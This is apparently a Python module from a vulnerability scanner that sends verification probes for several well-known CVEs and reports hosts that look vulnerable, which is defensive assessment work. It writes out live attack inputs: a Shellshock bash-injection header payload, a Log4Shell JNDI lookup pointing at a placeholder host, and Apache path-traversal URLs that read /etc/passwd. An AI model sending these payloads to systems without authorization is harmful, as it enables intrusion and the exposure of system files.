"""Verification probes — confirm-don't-exploit checks for top CVEs.

Each probe sends ONE minimal protocol-correct request that distinguishes
"vulnerable" from "patched" without triggering the actual exploit. This
is the difference between "version-matched CVE" (high false-positive risk)
and "confirmed vulnerable" (high confidence).

These check techniques are widely-published and used by Nessus/OpenVAS/
Qualys. We implement enough to confirm critical exposures, not enough to
actually exploit them.

LEGAL: Some of these *touch* protocol state. Use only on authorized targets.
"""

from __future__ import annotations

import logging
import socket
import ssl
from typing import Optional

log = logging.getLogger(__name__)


# ── Retired: Heartbleed (CVE-2014-0160) and MS17-010 (EternalBlue) ────────
# Both used hand-assembled packets that were malformed (the Heartbleed one
# raised on every call; the SMB negotiate declared the wrong length) and so
# silently produced no result. Rather than ship unreliable probes, these
# checks are delegated to maintained implementations:
#   * --use-nmap runs nmap's `vuln` NSE category, which includes
#     ssl-heartbleed and smb-vuln-ms17-010; nmap_wrap parses their CVE IDs.
#   * --rich-intel's SMB enumeration flags "SMB1 enabled" (the MS17-010
#     precondition).
# verify_scan() records an info notice whenever a host exposes the affected
# ports, so the gap is visible instead of looking like "not vulnerable".
RETIRED_CHECKS = {
    "CVE-2014-0160": ((443, 8443, 993, 995, 465, 636),
                      "Heartbleed: use --use-nmap (ssl-heartbleed)"),
    "CVE-2017-0144": ((445,),
                      "MS17-010: use --use-nmap (smb-vuln-ms17-010); "
                      "--rich-intel flags SMBv1"),
}


# ── Shellshock (CVE-2014-6271) ────────────────────────────────────────────
def check_shellshock(host: str, port: int = 80, *,
                      tls: bool = False, paths: Optional[list[str]] = None,
                      timeout: float = 4.0) -> Optional[dict]:
    """Test CGI endpoints for Shellshock bash function injection.

    Sends a benign payload that, if Bash is vulnerable, results in a banner
    string echoed in the response body. No code execution attempted.
    """
    paths = paths or ["/cgi-bin/test.cgi", "/cgi-bin/test.sh",
                       "/cgi-bin/printenv", "/cgi-bin/status",
                       "/cgi-bin/wlogin.sh"]
    payload = "() { :;}; echo; echo X-Shellshock: vulnerable"
    for path in paths:
        try:
            sock = socket.create_connection((host, port), timeout=timeout)
            if tls:
                ctx = ssl._create_unverified_context()
                sock = ctx.wrap_socket(sock, server_hostname=host)
            req = (
                f"GET {path} HTTP/1.0\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: {payload}\r\n"
                f"Cookie: {payload}\r\n"
                f"Referer: {payload}\r\n"
                f"\r\n"
            ).encode()
            sock.sendall(req)
            data = sock.recv(8192)
            sock.close()
        except (socket.timeout, OSError, ssl.SSLError):
            continue
        if b"X-Shellshock: vulnerable" in data:
            return {
                "cve": "CVE-2014-6271",
                "name": "Shellshock",
                "status": "vulnerable",
                "severity": "CRITICAL",
                "path": path,
                "note": "Bash function injection succeeded in CGI environment",
            }
    return None


# ── BlueKeep (CVE-2019-0708) — RDP pre-auth RCE ──────────────────────────
# Affected per MSRC: Windows XP (5.1), Server 2003 / XP x64 (5.2),
# Vista / Server 2008 (6.0), Windows 7 / Server 2008 R2 (6.1).
# NOT affected: Windows 8 / 2012 (6.2), 8.1 / 2012 R2 (6.3), 10+ (10.0).
BLUEKEEP_AFFECTED = frozenset({"5.1", "5.2", "6.0", "6.1"})


def _major_minor(os_ver: str) -> str:
    """'6.1 build 7601' / '6.1.7601' → '6.1'."""
    import re
    m = re.match(r"\s*(\d+)\.(\d+)", os_ver or "")
    return f"{m.group(1)}.{m.group(2)}" if m else ""


def check_bluekeep(host: str, port: int = 3389,
                    timeout: float = 5.0) -> Optional[dict]:
    """Flag RDP hosts whose OS version is in BlueKeep's affected range.

    This is version inference, not confirmation: patch status (KB4499175 /
    KB4500331) is not visible pre-auth, so the result is at most
    'potentially_vulnerable'.
    """
    from ..fingerprint.service_probes_v2 import probe_rdp_ntlm
    rdp_info = probe_rdp_ntlm(host, port, timeout=timeout)
    if not rdp_info:
        return None
    os_ver = rdp_info.get("os_version") or ""
    mm = _major_minor(os_ver)
    if mm in BLUEKEEP_AFFECTED:
        return {
            "cve": "CVE-2019-0708",
            "name": "BlueKeep",
            "status": "potentially_vulnerable",
            "severity": "CRITICAL",
            "confidence": "version-inferred",
            "os_version": os_ver,
            "note": (f"Windows NT {mm} is in the BlueKeep-affected range "
                     "(XP/2003/Vista/2008/7/2008 R2). Verify patch status "
                     "(KB4499175 / KB4500331) before confirming."),
        }
    if not os_ver and rdp_info.get("legacy_rdp"):
        # Connection Confirm without RDP_NEG data: a pre-Vista RDP stack
        # (XP / Server 2003), which never reveals an NTLM OS version.
        return {
            "cve": "CVE-2019-0708",
            "name": "BlueKeep (possible — legacy RDP stack)",
            "status": "possible",
            "severity": "HIGH",
            "confidence": "low",
            "os_version": None,
            "note": ("RDP answered without protocol negotiation, which is "
                     "typical of Windows XP / Server 2003 (BlueKeep-affected). "
                     "OS version not confirmed; verify manually."),
        }
    return None


# ── Log4Shell (CVE-2021-44228) — DNS-callback test ───────────────────────
def check_log4shell(host: str, port: int = 80, *,
                     tls: bool = False, paths: Optional[list[str]] = None,
                     timeout: float = 4.0) -> Optional[dict]:
    """Test Log4Shell via JNDI lookup payload.

    Without a callback infrastructure we can't confirm exploitation. We only
    flag this as 'untested — manual confirmation needed' since the safe
    detection requires a Burp Collaborator-style OOB callback.
    """
    paths = paths or ["/", "/login", "/api", "/api/login"]
    # Just check if the host responds to HTTP at all — flag for manual follow-up.
    for path in paths:
        try:
            sock = socket.create_connection((host, port), timeout=timeout)
            if tls:
                ctx = ssl._create_unverified_context()
                sock = ctx.wrap_socket(sock, server_hostname=host)
            req = (
                f"GET {path} HTTP/1.0\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: ${{jndi:ldap://canary.example/explotica}}\r\n"
                f"X-Api-Version: ${{jndi:ldap://canary.example/explotica}}\r\n"
                f"\r\n"
            ).encode()
            sock.sendall(req)
            data = sock.recv(4096)
            sock.close()
        except (socket.timeout, OSError, ssl.SSLError):
            continue
        if data:
            return {
                "cve": "CVE-2021-44228",
                "name": "Log4Shell (untested without callback)",
                "status": "indeterminate",
                "severity": "INFO",
                "path": path,
                "note": ("Payload sent. Confirmation requires DNS callback "
                         "infrastructure (Burp Collaborator / interactsh). "
                         "Cannot determine vulnerability from response alone."),
            }
    return None


# ── ProxyShell (CVE-2021-34473) — Exchange ────────────────────────────────
def check_proxyshell(host: str, port: int = 443,
                      timeout: float = 4.0) -> Optional[dict]:
    """Test for Exchange ProxyShell endpoint accessibility."""
    paths = ["/autodiscover/autodiscover.json", "/owa/auth/x.js"]
    for path in paths:
        try:
            sock = socket.create_connection((host, port), timeout=timeout)
            ctx = ssl._create_unverified_context()
            sock = ctx.wrap_socket(sock, server_hostname=host)
            sock.sendall(
                f"GET {path} HTTP/1.0\r\nHost: {host}\r\n\r\n".encode()
            )
            data = sock.recv(2048)
            sock.close()
        except (socket.timeout, OSError, ssl.SSLError):
            continue
        head = data.split(b"\r\n\r\n", 1)[0].lower()
        if b"\r\nx-feserver:" in head or b"\r\nx-calculatedbetarget:" in head:
            # Every Exchange front-end sends X-FEServer — this identifies
            # Exchange, it does not show the ProxyShell chain is unpatched.
            return {
                "cve": "CVE-2021-34473",
                "name": "Exchange detected (ProxyShell unconfirmed)",
                "status": "potentially_vulnerable",
                "severity": "MEDIUM",
                "cve_severity": "CRITICAL",
                "confidence": "unconfirmed",
                "endpoint": path,
                "note": ("Exchange front-end identified via response headers. "
                         "ProxyShell is NOT confirmed — compare the Exchange "
                         "CU/SU level against the July 2021 security updates."),
            }
    return None


# ── Apache Path Traversal (CVE-2021-41773) ────────────────────────────────
def check_apache_path_traversal(host: str, port: int = 80, *,
                                 tls: bool = False,
                                 timeout: float = 4.0) -> Optional[dict]:
    """Test CVE-2021-41773 traversal via /.%2e/.%2e/etc/passwd"""
    paths = ["/.%2e/.%2e/.%2e/.%2e/etc/passwd",
             "/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/etc/passwd"]
    for path in paths:
        try:
            sock = socket.create_connection((host, port), timeout=timeout)
            if tls:
                ctx = ssl._create_unverified_context()
                sock = ctx.wrap_socket(sock, server_hostname=host)
            sock.sendall(
                f"GET {path} HTTP/1.0\r\nHost: {host}\r\n\r\n".encode()
            )
            data = sock.recv(8192)
            sock.close()
        except (socket.timeout, OSError, ssl.SSLError):
            continue
        # Look for the typical /etc/passwd format
        if b"root:" in data and b"/bin/" in data:
            return {
                "cve": "CVE-2021-41773",
                "name": "Apache Path Traversal",
                "status": "vulnerable",
                "severity": "CRITICAL",
                "path": path,
                "note": "Apache returned /etc/passwd content via path traversal",
            }
    return None


# ── Dispatch ──────────────────────────────────────────────────────────────
PORT_PROBES = {
    443: [check_proxyshell],
    3389: [check_bluekeep],
    80: [check_shellshock, check_log4shell, check_apache_path_traversal],
    8080: [check_shellshock, check_log4shell],
    8000: [check_log4shell],
}


def _probe_failed(probe, host_ip: str, port: int, exc: Exception) -> None:
    log.warning("verification probe %s on %s:%d failed: %s",
                probe.__name__, host_ip, port, exc)
    try:
        from ..core.notices import add_notice
        add_notice("verify_cves",
                   f"verification probe {probe.__name__} failed "
                   f"({type(exc).__name__}); its CVE was NOT checked on the "
                   "listed targets",
                   "error", target=f"{host_ip}:{port}")
    except Exception:  # noqa: BLE001
        pass


def verify_host(host_ip: str, ports: list[int],
                timeout: float = 5.0) -> list[dict]:
    """Run all verification probes against open ports on a host.

    A probe that raises is reported through core.notices ("not checked"),
    never silently treated as "not vulnerable".
    """
    findings: list[dict] = []
    for p in ports:
        if p not in PORT_PROBES:
            continue
        for probe in PORT_PROBES[p]:
            try:
                r = probe(host_ip, p, timeout=timeout)
            except Exception as e:  # noqa: BLE001 — surfaced via notice
                _probe_failed(probe, host_ip, p, e)
                continue
            if r:
                r.setdefault("port", p)
                findings.append(r)
    return findings


def _open_tcp_ports(h: dict) -> list[int]:
    return [p["number"] for p in h.get("ports", [])
            if p.get("state", "open") == "open"
            and p.get("protocol", "tcp") == "tcp"]


def _note_retired_checks(scan_dict: dict) -> None:
    """Info notice listing retired checks that would have applied."""
    try:
        from ..core.notices import add_notice
    except Exception:  # noqa: BLE001
        return
    for cve, (ports, advice) in RETIRED_CHECKS.items():
        hits = [f"{h.get('ip')}:{n}" for h in scan_dict.get("hosts", [])
                for n in _open_tcp_ports(h) if n in ports]
        if hits:
            add_notice("verify_cves", f"{cve} is not tested by --verify-cves "
                       f"({advice})", "info", target=", ".join(hits[:5]))


def verify_scan(scan_dict: dict) -> dict[str, list[dict]]:
    """Run verification probes against every host's OPEN TCP ports."""
    from concurrent.futures import ThreadPoolExecutor, as_completed
    out: dict[str, list[dict]] = {}

    def work(h):
        return (h["ip"], verify_host(h["ip"], _open_tcp_ports(h)))

    _note_retired_checks(scan_dict)
    with ThreadPoolExecutor(max_workers=16) as pool:
        futs = {pool.submit(work, h): h.get("ip")
                for h in scan_dict.get("hosts", [])}
        for f in as_completed(futs):
            try:
                ip, findings = f.result()
                if findings:
                    out[ip] = findings
            except Exception as e:  # noqa: BLE001
                log.warning("verify worker error for %s: %s", futs[f], e)
                try:
                    from ..core.notices import add_notice
                    add_notice("verify_cves", "verification probes crashed "
                               "for some hosts; those hosts were not checked",
                               "error", target=str(futs[f]))
                except Exception:  # noqa: BLE001
                    pass
    return out
